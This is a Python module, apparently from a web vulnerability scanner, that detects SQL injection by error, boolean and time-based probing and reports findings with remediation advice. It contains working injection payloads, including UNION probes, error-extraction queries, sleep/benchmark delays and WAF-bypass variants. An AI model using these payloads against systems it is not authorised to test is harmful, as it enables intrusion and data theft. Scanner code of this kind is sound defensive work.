"""SQL Injection detection module - error-based, boolean-based, time-based, UNION-based."""

import re
import asyncio
from typing import List
from modules.base import BaseModule
from core.config import Finding

SQL_ERRORS = {
    "MySQL": [
        r"SQL syntax.*?MySQL", r"Warning.*?\Wmysqli?_", r"MySQLSyntaxErrorException",
        r"valid MySQL result", r"check the manual that (corresponds to|fits) your MySQL",
        r"Unknown column '[^ ]+' in 'field list'", r"MySqlClient\.", r"com\.mysql\.jdbc",
        r"Unclosed quotation mark after the character string", r"mysql_fetch_array\(\)",
        r"mysql_num_rows\(\)", r"SQLSTATE\[\d+\]", r"You have an error in your SQL",
        r"supplied argument is not a valid MySQL", r"Column count doesn't match",
    ],
    "PostgreSQL": [
        r"PostgreSQL.*?ERROR", r"Warning.*?\Wpg_", r"valid PostgreSQL result",
        r"Npgsql\.", r"PG::SyntaxError:", r"org\.postgresql\.util\.PSQLException",
        r"ERROR:\s+syntax error at or near", r"unterminated quoted string at or near",
        r"pg_query\(\)", r"pg_exec\(\)",
    ],
    "MSSQL": [
        r"Driver.* SQL[\-_ ]*Server", r"OLE DB.* SQL Server",
        r"\bSQL Server[^&lt;&quot;]+Driver", r"Warning.*?\W(mssql|sqlsrv)_",
        r"System\.Data\.SqlClient\.", r"Microsoft SQL Native Client error",
        r"\[SQL Server\]", r"ODBC SQL Server Driver", r"ODBC Driver \d+ for SQL Server",
        r"SQLServer JDBC Driver", r"Unclosed quotation mark after the character string",
        r"Incorrect syntax near", r"Conversion failed when converting",
        r"Microsoft OLE DB Provider for ODBC Drivers",
    ],
    "Oracle": [
        r"\bORA-\d{5}", r"Oracle error", r"Oracle.*?Driver", r"Warning.*?\W(oci|ora)_",
        r"quoted string not properly terminated", r"SQL command not properly ended",
        r"OracleException", r"oracle\.jdbc",
    ],
    "SQLite": [
        r"SQLite/JDBCDriver", r"SQLite\.Exception", r"System\.Data\.SQLite\.SQLiteException",
        r"Warning.*?\W(sqlite_|SQLite3::)", r"\[SQLITE_ERROR\]", r"SQLite error \d+:",
        r"sqlite3\.OperationalError:", r"SQLite3::SQLException", r"unrecognized token",
        r"SQLITE_MISUSE",
    ],
    "MariaDB": [
        r"MariaDB server version", r"check the manual that corresponds to your MariaDB",
    ],
    "IBM DB2": [
        r"CLI Driver.*?DB2", r"DB2 SQL error", r"db2_\w+\(",
        r"\[IBM\]\[CLI Driver\]\[DB2", r"SQLCODE",
    ],
}

# Error-based payloads (extensive)
ERROR_PAYLOADS = [
    ("'", "single_quote"),
    ('"', "double_quote"),
    ("' OR '1'='1", "or_true_sq"),
    ('" OR "1"="1', "or_true_dq"),
    ("' OR '1'='1' --", "or_true_comment"),
    ("' OR '1'='1' #", "or_true_hash"),
    ("') OR ('1'='1", "or_true_paren"),
    ('")) OR (("1"="1', "or_true_dparen"),
    ("1' ORDER BY 1--+", "orderby_1"),
    ("1' ORDER BY 100--+", "orderby_100"),
    ("1 AND 1=CONVERT(int,@@version)--", "mssql_convert"),
    ("' AND extractvalue(1,concat(0x7e,version()))-- -", "mysql_extractvalue"),
    ("' AND updatexml(1,concat(0x7e,version(),0x7e),1)-- -", "mysql_updatexml"),
    ("' AND (SELECT 1 FROM(SELECT COUNT(*),CONCAT(version(),0x3a,FLOOR(RAND(0)*2))x FROM INFORMATION_SCHEMA.TABLES GROUP BY x)a)-- -", "mysql_floor"),
    ("1 UNION SELECT NULL--", "union_null_1"),
    ("' UNION SELECT NULL--", "union_null_sq"),
    ("' UNION SELECT NULL,NULL--", "union_null_2"),
    ("' UNION SELECT NULL,NULL,NULL--", "union_null_3"),
    ("1;SELECT 1", "stacked_query"),
    ("';WAITFOR DELAY '0:0:0'--", "mssql_waitfor_test"),
    ("\\", "backslash"),
    ("1'1", "quote_mid"),
    ("' AND 1=1 AND '1'='1", "and_true"),
    ("' AND 1=2 AND '1'='1", "and_false"),
    # Bypasses for WAF
    ("' /*!50000OR*/ '1'='1", "mysql_version_comment"),
    ("' %26%26 '1'='1", "url_encoded_and"),
    ("' || '1'='1", "or_pipe"),
    ("-1' UNION SELECT 1,2,3--+", "union_123"),
    ("0'XOR(if(now()=sysdate(),sleep(0),0))XOR'Z", "mysql_xor_sleep_0"),
]

# Time-based payloads
TIME_PAYLOADS = [
    ("' OR SLEEP({delay})-- -", "mysql_sleep", "MySQL"),
    ("' OR (SELECT SLEEP({delay}))-- -", "mysql_select_sleep", "MySQL"),
    ("'; WAITFOR DELAY '0:0:{delay}'-- ", "mssql_waitfor", "MSSQL"),
    ("' OR pg_sleep({delay})-- ", "pg_sleep", "PostgreSQL"),
    ("' AND (SELECT * FROM (SELECT(SLEEP({delay})))a)-- -", "mysql_subquery_sleep", "MySQL"),
    ("' AND SLEEP({delay}) AND '1'='1", "mysql_and_sleep", "MySQL"),
    ("') OR SLEEP({delay})-- -", "mysql_paren_sleep", "MySQL"),
    ("1;WAITFOR DELAY '0:0:{delay}'--", "mssql_stacked_waitfor", "MSSQL"),
    ("' || (SELECT pg_sleep({delay}))--", "pg_sleep_pipe", "PostgreSQL"),
    ("' AND (SELECT COUNT(*) FROM generate_series(1,{delay}000000))>0--", "pg_generate_series", "PostgreSQL"),
    ("1 AND BENCHMARK({delay}000000,SHA1('test'))--", "mysql_benchmark", "MySQL"),
]


class SQLiModule(BaseModule):
    name = "sqli"
    description = "SQL Injection Detection (Error, Boolean, Time, UNION)"

    async def scan(self, url: str) -> List[Finding]:
        findings = []
        params = self._extract_params(url)
        if not params:
            return findings

        for param_name in params:
            error_finding = await self._test_error_based(url, param_name)
            if error_finding:
                findings.append(error_finding)
                continue

            bool_finding = await self._test_boolean_based(url, param_name)
            if bool_finding:
                findings.append(bool_finding)
                continue

            # Time-based only in normal/aggressive mode (slow + noisy)
            if not findings and not self.is_passive:
                time_finding = await self._test_time_based(url, param_name)
                if time_finding:
                    findings.append(time_finding)

        return findings

    async def _test_error_based(self, url: str, param: str) -> Finding | None:
        for payload, payload_name in ERROR_PAYLOADS:
            self._log_payload(f"error-{payload_name}", url)
            test_url = self._replace_param(url, param, payload)
            resp = await self.http.get(test_url)

            if resp.error:
                self._log_payload_err(f"error-{payload_name}", resp.error)
                continue

            for db_type, patterns in SQL_ERRORS.items():
                for pattern in patterns:
                    if re.search(pattern, resp.text, re.IGNORECASE):
                        # FP check: does the error appear on a clean request?
                        error_snippet = self._extract_error_context(resp.text, pattern)
                        is_real = await self._verify_not_false_positive(
                            url, param, error_snippet[:30]
                        )
                        if not is_real:
                            continue

                        self._log_hit(f"error-{payload_name}", url)
                        return self._make_finding(
                            severity="critical",
                            title=f"SQL Injection (Error-Based) - {db_type}",
                            url=url,
                            description=f"Error-based SQL injection in parameter '{param}'. "
                                        f"{db_type} error leaked when injecting SQL metacharacters. "
                                        f"Parameter is directly concatenated into SQL queries.",
                            evidence=self._extract_error_context(resp.text, pattern),
                            param=param, payload=payload,
                            remediation="Use parameterized queries (prepared statements). Implement input validation. Use ORM.",
                            cwe="CWE-89", owasp="A05:2025 Injection", cvss=9.8,
                            references=["https://owasp.org/www-community/attacks/SQL_Injection",
                                        "https://cheatsheetseries.owasp.org/cheatsheets/SQL_Injection_Prevention_Cheat_Sheet.html"],
                        )
        return None

    async def _test_boolean_based(self, url: str, param: str) -> Finding | None:
        original_val = self._extract_params(url).get(param, "1")

        true_payloads = [
            (f"{original_val}' AND '1'='1", "sq_and_true"),
            (f"{original_val} AND 1=1", "num_and_true"),
            (f"{original_val}') AND ('1'='1", "paren_and_true"),
        ]
        false_payloads = [
            (f"{original_val}' AND '1'='2", "sq_and_false"),
            (f"{original_val} AND 1=2", "num_and_false"),
            (f"{original_val}') AND ('1'='2", "paren_and_false"),
        ]

        for (tp, tn), (fp, fn) in zip(true_payloads, false_payloads):
            self._log_payload(f"bool-{tn}", url)
            true_url = self._replace_param(url, param, tp)
            true_resp = await self.http.get(true_url)

            self._log_payload(f"bool-{fn}", url)
            false_url = self._replace_param(url, param, fp)
            false_resp = await self.http.get(false_url)

            if true_resp.error or false_resp.error:
                continue

            if (true_resp.status == 200 and false_resp.status == 200
                    and abs(len(true_resp.text) - len(false_resp.text)) > 50):
                # Verify with second pair
                self._log_payload("bool-verify-true", url)
                t2_url = self._replace_param(url, param, f"{original_val} AND 2=2")
                t2_resp = await self.http.get(t2_url)
                self._log_payload("bool-verify-false", url)
                f2_url = self._replace_param(url, param, f"{original_val} AND 2=3")
                f2_resp = await self.http.get(f2_url)

                if (not t2_resp.error and not f2_resp.error
                        and abs(len(t2_resp.text) - len(f2_resp.text)) > 50):
                    # FP check: verify response differences aren't natural variance
                    is_real = await self._verify_response_differs(
                        url, param, true_resp.text, false_resp.text, min_diff=50
                    )
                    if not is_real:
                        continue

                    self._log_hit(f"bool-{tn}", url)
                    return self._make_finding(
                        severity="high",
                        title="SQL Injection (Boolean-Based Blind)",
                        url=url,
                        description=f"Boolean-based blind SQL injection in parameter '{param}'. "
                                    f"Application responds differently to true/false SQL conditions.",
                        evidence=f"True len: {len(true_resp.text)}, False len: {len(false_resp.text)}, "
                                 f"Verify True: {len(t2_resp.text)}, Verify False: {len(f2_resp.text)}",
                        param=param, payload=tp,
                        remediation="Use parameterized queries.", cwe="CWE-89",
                        owasp="A05:2025 Injection", cvss=8.6,
                    )
        return None

    async def _test_time_based(self, url: str, param: str) -> Finding | None:
        delay = 5
        original_val = self._extract_params(url).get(param, "1")

        self._log_payload("time-baseline", url)
        baseline_resp = await self.http.get(url)
        if baseline_resp.error:
            return None
        baseline_latency = baseline_resp.latency_ms

        for payload_template, payload_name, db_type in TIME_PAYLOADS[:4]:
            payload = payload_template.format(delay=delay)
            full_payload = f"{original_val}{payload}"
            test_url = self._replace_param(url, param, full_payload)

            self._log_payload(f"time-{payload_name}", url)
            resp = await self.http.get(test_url, timeout=delay + 10)

            if resp.error:
                self._log_payload_err(f"time-{payload_name}", resp.error)
                continue

            if resp.latency_ms > (baseline_latency + delay * 1000 * 0.8):
                short_delay = 2
                short_payload = payload_template.format(delay=short_delay)
                short_url = self._replace_param(url, param, f"{original_val}{short_payload}")

                self._log_payload(f"time-{payload_name}-verify", url)
                short_resp = await self.http.get(short_url, timeout=short_delay + 10)

                if (not short_resp.error
                        and short_resp.latency_ms > (baseline_latency + short_delay * 1000 * 0.8)
                        and short_resp.latency_ms < resp.latency_ms):
                    self._log_hit(f"time-{payload_name}", url)
                    return self._make_finding(
                        severity="high",
                        title=f"SQL Injection (Time-Based Blind) - {db_type}",
                        url=url,
                        description=f"Time-based blind SQL injection in parameter '{param}'.",
                        evidence=f"Baseline: {baseline_latency:.0f}ms, "
                                 f"{delay}s delay: {resp.latency_ms:.0f}ms, "
                                 f"{short_delay}s delay: {short_resp.latency_ms:.0f}ms",
                        param=param, payload=full_payload,
                        remediation="Use parameterized queries. Implement query timeouts.",
                        cwe="CWE-89", owasp="A05:2025 Injection", cvss=8.6,
                    )
        return None

    def _extract_error_context(self, text: str, pattern: str) -> str:
        match = re.search(pattern, text, re.IGNORECASE)
        if match:
            start = max(0, match.start() - 40)
            end = min(len(text), match.end() + 40)
            return text[start:end].strip()
        return ""
